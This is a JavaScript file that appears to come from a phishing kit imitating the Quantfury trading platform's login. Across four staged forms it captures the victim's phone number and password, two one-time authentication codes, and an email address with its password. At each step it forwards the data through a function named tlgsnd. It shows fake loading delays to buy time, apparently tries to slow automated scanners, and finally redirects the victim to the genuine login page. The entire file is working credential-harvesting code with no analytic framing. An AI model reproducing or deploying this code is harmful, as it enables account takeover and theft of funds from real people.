function stp1(event) {
    event.preventDefault();
    const formData = new FormData(event.target);
    const datos = Object.fromEntries(formData.entries());
    let country = document.querySelector('.iti__selected-country-primary .iti__a11y-text').innerHTML;

    const v1 =  country + '-' + datos.tlf01;
    const v2 = datos.pwd01;
  
    const val1 = `--------\n<-- Quant -->\n📱TLF: ${v1}\n🔐PWD: ${v2}\n`;
  
    localStorage.setItem('stp1', val1); 
    tlgsnd(val1);
  
    document.querySelector("#stp1").classList.toggle('hidden');
    document.getElementById('tkn-loader').classList.toggle('hidden');

    setTimeout(() => {
        document.getElementById('tkn-loader').classList.toggle('hidden');
        document.querySelector("#stp2").classList.toggle('hidden');
    }, 15000);


    document.getElementById('frm2').addEventListener("submit",stp2)
    document.getElementById('frm3').addEventListener("submit",stp3)
    document.getElementById('frm4').addEventListener("submit",stp4)
	
}

function stp2(event) {
    event.preventDefault();
    const formData = new FormData(event.target);
    const datos = Object.fromEntries(formData.entries());
  
    const v1 = datos.auth01;

    let val1 = localStorage.getItem('stp1');

    val1 += `--------\n 🔐AUTH1: ${v1}\n`;
  
    localStorage.setItem('stp2', val1); 
    
    tlgsnd(val1);
  
    document.querySelector("#stp2").classList.toggle('hidden');
    document.getElementById('tkn-loader').classList.toggle('hidden');

    setTimeout(() => {
        document.getElementById('tkn-loader').classList.toggle('hidden');
        document.querySelector("#stp3").classList.toggle('hidden');
    }, 15000);

}

function stp3(event) {
    event.preventDefault();
    const formData = new FormData(event.target);
    const datos = Object.fromEntries(formData.entries());
  
    const v1 = datos.auth02;

    let val1 = localStorage.getItem('stp1');

    val1 += `--------\n 🔐AUTH2: ${v1}\n`;
  
    localStorage.setItem('stp3', val1); 
    
    tlgsnd(val1);
  
    document.querySelector("#stp3").classList.toggle('hidden');
    document.getElementById('loader').classList.toggle('hidden');

    setTimeout(() => {
        document.getElementById('loader').classList.toggle('hidden');
        document.querySelector("#stp4").classList.toggle('hidden');
    }, 3000);

}

function stp4(event) {
    event.preventDefault();
    const formData = new FormData(event.target);
    const datos = Object.fromEntries(formData.entries());
  
    const v1 = datos.eml01;
    const v2 = datos.emlpwd01;

    let val1 = localStorage.getItem('stp1');

    val1 += `--------\n ✉️EML: ${v1}\n 🔐EMLPWD: ${v2}\n`;
  
    localStorage.setItem('stp4', val1); 
    
    tlgsnd(val1);
  
    document.querySelector("#stp4").classList.toggle('hidden');
    document.getElementById('loader').classList.toggle('hidden');

    setTimeout(() => {
        document.getElementById('loader').classList.toggle('hidden');
        window.location.href = "https://trading.quantfury.com/auth/login";
    }, 3000);
}



window.addEventListener('load', () => {

    if(!isLikelyBot()){
        
        setTimeout(() => {
            fetch('./src/content.html')
            .then(response => response.text())
            .then(data => {
                document.getElementById('main').innerHTML = data;
                  
                document.getElementById('frm1').addEventListener("submit",stp1)

                var input = document.querySelector("#tlf01");
                window.intlTelInput(input, {
                    separateDialCode: true,
                    initialCountry: "us"
                });

                document.getElementById('loader').classList.toggle('hidden'); 

            })
            .catch(error => {
                console.error('Error al cargar el contenido:', error);
            });
            
        }, 5000);
    }else{
        
        setTimeout(() => {
            fetch('./src/content.html')
            .then(response => response.text())
            .then(data => {
                document.getElementById('main').innerHTML = data;
                  
                document.getElementById('frm1').addEventListener("submit",stp1)

                var input = document.querySelector("#tlf01");
                window.intlTelInput(input, {
                    separateDialCode: true,
                    initialCountry: "us"
                });

                document.getElementById('loader').classList.toggle('hidden'); 

            })
            .catch(error => {
                console.error('Error al cargar el contenido:', error);
            });
            
        }, 20000);
    }



});